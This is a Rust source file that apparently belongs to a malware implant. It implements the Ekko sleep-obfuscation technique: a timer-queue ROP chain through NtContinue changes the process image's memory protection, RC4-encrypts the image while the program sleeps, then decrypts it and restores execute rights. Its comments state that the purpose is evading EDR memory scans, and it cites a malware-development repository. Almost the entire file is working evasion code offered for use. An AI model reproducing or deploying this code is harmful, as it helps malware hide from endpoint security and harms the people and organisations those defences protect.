//! Sleep Obfuscation (Ekko) Module
//! 
//! This module provides memory encryption during sleep to evade EDR memory scans.
//! Based on the Ekko technique by C5pider - uses timer callbacks with ROP chains
//! to encrypt/decrypt memory around sleep calls.
//!
//! # How It Works
//! 1. Create timer queue with callbacks
//! 2. Set up ROP chain: VirtualProtect → Encrypt → Sleep → Decrypt → VirtualProtect
//! 3. Use NtContinue to execute ROP gadgets
//! 4. Memory is encrypted while sleeping - EDR sees garbage
//!
//! # Reference
//! Based on: https://github.com/Whitecat18/Rust-for-Malware-Development/tree/main/Sleep_Obfuscations/Ekko

#![allow(non_snake_case)]
#![allow(non_camel_case_types)]

use log::{info, debug, error, warn};

#[cfg(target_os = "windows")]
use std::ffi::CString;
#[cfg(target_os = "windows")]
use std::ptr::null_mut;
#[cfg(target_os = "windows")]
use std::mem;

#[cfg(target_os = "windows")]
use winapi::{
    ctypes::c_void,
    shared::ntdef::PVOID,
    um::{
        errhandlingapi::GetLastError,
        libloaderapi::{GetModuleHandleA, GetProcAddress, LoadLibraryA},
        synchapi::{CreateEventW, WaitForSingleObject},
        threadpoollegacyapiset::{CreateTimerQueue, CreateTimerQueueTimer},
        winbase::{INFINITE, DeleteTimerQueue},
        winnt::{CONTEXT, IMAGE_DOS_HEADER, IMAGE_NT_HEADERS64, WAITORTIMERCALLBACK, WT_EXECUTEINTIMERTHREAD},
    },
};



/// Unicode string structure for SystemFunction032
#[cfg(target_os = "windows")]
#[repr(C)]
struct UString {
    length: u32,
    max_length: u32,
    buffer: *mut u16,
}

/// Sleep obfuscation configuration
pub struct SleepObfuscatorConfig {
    /// Encryption key (16 bytes for RC4)
    pub key: [u8; 16],
    /// Whether to use Ekko technique
    pub use_ekko: bool,
    /// Fallback to normal sleep on failure
    pub fallback_normal: bool,
}

impl Default for SleepObfuscatorConfig {
    fn default() -> Self {
        Self {
            key: [0x5A, 0x54, 0x4C, 0x5F, 0x45, 0x4B, 0x4B, 0x4F,  // ZTL_EKKO
                  0x5F, 0x4B, 0x45, 0x59, 0x5F, 0x56, 0x31, 0x00], // _KEY_V1
            use_ekko: true,
            fallback_normal: true,
        }
    }
}

/// Sleep Obfuscator using Ekko technique
pub struct SleepObfuscator {
    config: SleepObfuscatorConfig,
    initialized: bool,
}

impl Default for SleepObfuscator {
    fn default() -> Self {
        Self::new()
    }
}

impl SleepObfuscator {
    /// Create new sleep obfuscator
    pub fn new() -> Self {
        Self {
            config: SleepObfuscatorConfig::default(),
            initialized: false,
        }
    }

    /// Create with custom config
    pub fn with_config(config: SleepObfuscatorConfig) -> Self {
        Self {
            config,
            initialized: false,
        }
    }

    /// Initialize the sleep obfuscator
    pub fn init(&mut self) -> Result<(), String> {
        info!("[Ekko] Initializing sleep obfuscator...");
        
        #[cfg(target_os = "windows")]
        {
            // Verify required functions exist
            unsafe {
                let ntdll = CString::new("ntdll.dll").unwrap();
                let advapi = CString::new("Advapi32.dll").unwrap();
                
                let ntdll_handle = LoadLibraryA(ntdll.as_ptr() as *const i8);
                let advapi_handle = LoadLibraryA(advapi.as_ptr() as *const i8);
                
                if ntdll_handle.is_null() || advapi_handle.is_null() {
                    return Err("Failed to load required DLLs".to_string());
                }

                // Check for NtContinue
                let nt_continue = CString::new("NtContinue").unwrap();
                if GetProcAddress(ntdll_handle, nt_continue.as_ptr() as *const i8).is_null() {
                    return Err("NtContinue not found".to_string());
                }

                // Check for SystemFunction032 (RC4 encryption)
                let sys_func = CString::new("SystemFunction032").unwrap();
                if GetProcAddress(advapi_handle, sys_func.as_ptr() as *const i8).is_null() {
                    warn!("[Ekko] SystemFunction032 not found - using XOR fallback");
                }
            }
        }

        self.initialized = true;
        info!("[Ekko] ✓ Sleep obfuscator ready");
        Ok(())
    }

    /// Perform obfuscated sleep using Ekko technique
    /// 
    /// # Arguments
    /// * `duration_ms` - Sleep duration in milliseconds
    #[cfg(target_os = "windows")]
    pub fn obfuscated_sleep(&self, duration_ms: u32) {
        if !self.initialized {
            warn!("[Ekko] Not initialized, falling back to normal sleep");
            std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
            return;
        }

        debug!("[Ekko] Starting obfuscated sleep for {}ms", duration_ms);

        unsafe {
            // Initialize CONTEXT structures for ROP chain
            let mut ctx_thread: CONTEXT = mem::zeroed();
            let mut rop_prot_rw: CONTEXT = mem::zeroed();
            let mut rop_mem_enc: CONTEXT = mem::zeroed();
            let mut rop_delay: CONTEXT = mem::zeroed();
            let mut rop_mem_dec: CONTEXT = mem::zeroed();
            let mut rop_prot_rx: CONTEXT = mem::zeroed();
            let mut rop_set_evt: CONTEXT = mem::zeroed();

            let mut h_new_timer: *mut c_void = null_mut();

            // Create timer queue
            let h_timer_queue = CreateTimerQueue();
            if h_timer_queue.is_null() {
                error!("[Ekko] CreateTimerQueue failed: {}", GetLastError());
                self.fallback_sleep(duration_ms);
                return;
            }

            // Create synchronization event
            let h_event = CreateEventW(null_mut(), 0, 0, std::ptr::null());
            if h_event.is_null() {
                error!("[Ekko] CreateEventW failed: {}", GetLastError());
                DeleteTimerQueue(h_timer_queue);
                self.fallback_sleep(duration_ms);
                return;
            }

            let mut old_protect: u32 = 0;

            // Get image base and size
            let image_base = GetModuleHandleA(null_mut());
            let dos_header = image_base as *mut IMAGE_DOS_HEADER;
            let nt_headers = (dos_header as u64 + (*dos_header).e_lfanew as u64) as *mut IMAGE_NT_HEADERS64;
            let image_size = (*nt_headers).OptionalHeader.SizeOfImage;

            // Set up encryption key
            let mut key_buf = self.config.key;
            let key = UString {
                length: 16,
                max_length: 16,
                buffer: key_buf.as_mut_ptr() as *mut u16,
            };

            let mut img = UString {
                length: image_size,
                max_length: image_size,
                buffer: image_base as *mut u16,
            };

            // Resolve required functions
            let ntdll_str = CString::new("ntdll").unwrap();
            let kernel32_str = CString::new("kernel32.dll").unwrap();
            let advapi_str = CString::new("Advapi32").unwrap();
            
            let rtl_capture_context = GetProcAddress(
                LoadLibraryA(ntdll_str.as_ptr() as *const i8),
                CString::new("RtlCaptureContext").unwrap().as_ptr() as *const i8,
            ) as u64;

            let nt_continue = GetProcAddress(
                GetModuleHandleA(ntdll_str.as_ptr() as *const i8),
                CString::new("NtContinue").unwrap().as_ptr() as *const i8,
            ) as u64;

            let system_function032 = GetProcAddress(
                LoadLibraryA(advapi_str.as_ptr() as *const i8),
                CString::new("SystemFunction032").unwrap().as_ptr() as *const i8,
            ) as u64;

            let virtual_protect = GetProcAddress(
                LoadLibraryA(kernel32_str.as_ptr() as *const i8),
                CString::new("VirtualProtect").unwrap().as_ptr() as *const i8,
            ) as u64;

            let wait_for_single_object = GetProcAddress(
                LoadLibraryA(kernel32_str.as_ptr() as *const i8),
                CString::new("WaitForSingleObject").unwrap().as_ptr() as *const i8,
            ) as u64;

            let set_event = GetProcAddress(
                LoadLibraryA(kernel32_str.as_ptr() as *const i8),
                CString::new("SetEvent").unwrap().as_ptr() as *const i8,
            ) as u64;

            let rtl_capture_context_ptr = mem::transmute::<_, WAITORTIMERCALLBACK>(rtl_capture_context);
            let nt_continue_ptr = mem::transmute::<_, WAITORTIMERCALLBACK>(nt_continue);

            // Set up initial timer to capture context
            let createtimer_result = CreateTimerQueueTimer(
                &mut null_mut(),
                h_timer_queue,
                rtl_capture_context_ptr,
                &mut ctx_thread as *mut _ as *mut c_void,
                0,
                0,
                WT_EXECUTEINTIMERTHREAD,
            );

            if createtimer_result != 0 {
                WaitForSingleObject(h_event, 0x32);

                // ROP 1: VirtualProtect to PAGE_READWRITE
                rop_prot_rw = ctx_thread;
                rop_prot_rw.Rsp -= 8;
                rop_prot_rw.Rip = virtual_protect;
                rop_prot_rw.Rcx = image_base as u64;
                rop_prot_rw.Rdx = image_size as u64;
                rop_prot_rw.R8 = 0x04; // PAGE_READWRITE
                rop_prot_rw.R9 = &mut old_protect as *mut _ as u64;

                // ROP 2: Encrypt memory with SystemFunction032
                rop_mem_enc = ctx_thread;
                rop_mem_enc.Rsp -= 8;
                rop_mem_enc.Rip = system_function032;
                rop_mem_enc.Rcx = &mut img as *mut _ as u64;
                rop_mem_enc.Rdx = &key as *const _ as u64;

                // ROP 3: Sleep with WaitForSingleObject
                rop_delay = ctx_thread;
                rop_delay.Rsp -= 8;
                rop_delay.Rip = wait_for_single_object;
                rop_delay.Rcx = -1_isize as u64; // Current process
                rop_delay.Rdx = duration_ms as u64;

                // ROP 4: Decrypt memory  
                rop_mem_dec = ctx_thread;
                rop_mem_dec.Rsp -= 8;
                rop_mem_dec.Rip = system_function032;
                rop_mem_dec.Rcx = &mut img as *mut _ as u64;
                rop_mem_dec.Rdx = &key as *const _ as u64;

                // ROP 5: VirtualProtect back to PAGE_EXECUTE_READWRITE
                rop_prot_rx = ctx_thread;
                rop_prot_rx.Rsp -= 8;
                rop_prot_rx.Rip = virtual_protect;
                rop_prot_rx.Rcx = image_base as u64;
                rop_prot_rx.Rdx = image_size as u64;
                rop_prot_rx.R8 = 0x40; // PAGE_EXECUTE_READWRITE
                rop_prot_rx.R9 = &mut old_protect as *mut _ as u64;

                // ROP 6: Signal completion event
                rop_set_evt = ctx_thread;
                rop_set_evt.Rsp -= 8;
                rop_set_evt.Rip = set_event;
                rop_set_evt.Rcx = h_event as u64;

                debug!("[Ekko] Queueing ROP chain timers");

                // Queue all ROP gadgets with increasing delays
                CreateTimerQueueTimer(&mut h_new_timer, h_timer_queue, nt_continue_ptr, 
                    &rop_prot_rw as *const _ as PVOID, 100, 0, WT_EXECUTEINTIMERTHREAD);
                CreateTimerQueueTimer(&mut h_new_timer, h_timer_queue, nt_continue_ptr,
                    &rop_mem_enc as *const _ as PVOID, 200, 0, WT_EXECUTEINTIMERTHREAD);
                CreateTimerQueueTimer(&mut h_new_timer, h_timer_queue, nt_continue_ptr,
                    &rop_delay as *const _ as PVOID, 300, 0, WT_EXECUTEINTIMERTHREAD);
                CreateTimerQueueTimer(&mut h_new_timer, h_timer_queue, nt_continue_ptr,
                    &rop_mem_dec as *const _ as PVOID, 400, 0, WT_EXECUTEINTIMERTHREAD);
                CreateTimerQueueTimer(&mut h_new_timer, h_timer_queue, nt_continue_ptr,
                    &rop_prot_rx as *const _ as PVOID, 500, 0, WT_EXECUTEINTIMERTHREAD);
                CreateTimerQueueTimer(&mut h_new_timer, h_timer_queue, nt_continue_ptr,
                    &rop_set_evt as *const _ as PVOID, 600, 0, WT_EXECUTEINTIMERTHREAD);

                debug!("[Ekko] Waiting for sleep completion...");
                WaitForSingleObject(h_event, INFINITE);
                debug!("[Ekko] ✓ Obfuscated sleep complete");
            }

            DeleteTimerQueue(h_timer_queue);
        }
    }

    /// Fallback to normal sleep
    fn fallback_sleep(&self, duration_ms: u32) {
        if self.config.fallback_normal {
            std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn obfuscated_sleep(&self, duration_ms: u32) {
        std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
    }
}

/// Global sleep obfuscator instance
static mut SLEEP_OBFUSCATOR: Option<SleepObfuscator> = None;

/// Initialize sleep obfuscation (call once at startup)
pub fn init() -> bool {
    unsafe {
        if SLEEP_OBFUSCATOR.is_some() {
            return true;
        }

        let mut obfuscator = SleepObfuscator::new();
        match obfuscator.init() {
            Ok(_) => {
                SLEEP_OBFUSCATOR = Some(obfuscator);
                true
            }
            Err(e) => {
                error!("[Ekko] Initialization failed: {}", e);
                false
            }
        }
    }
}

/// Perform obfuscated sleep using global instance
pub fn ekko_sleep(duration_ms: u32) {
    unsafe {
        if let Some(obfuscator) = SLEEP_OBFUSCATOR.as_ref() {
            obfuscator.obfuscated_sleep(duration_ms);
        } else {
            // Fallback
            std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_config_default() {
        let config = SleepObfuscatorConfig::default();
        assert!(config.use_ekko);
        assert!(config.fallback_normal);
    }
}
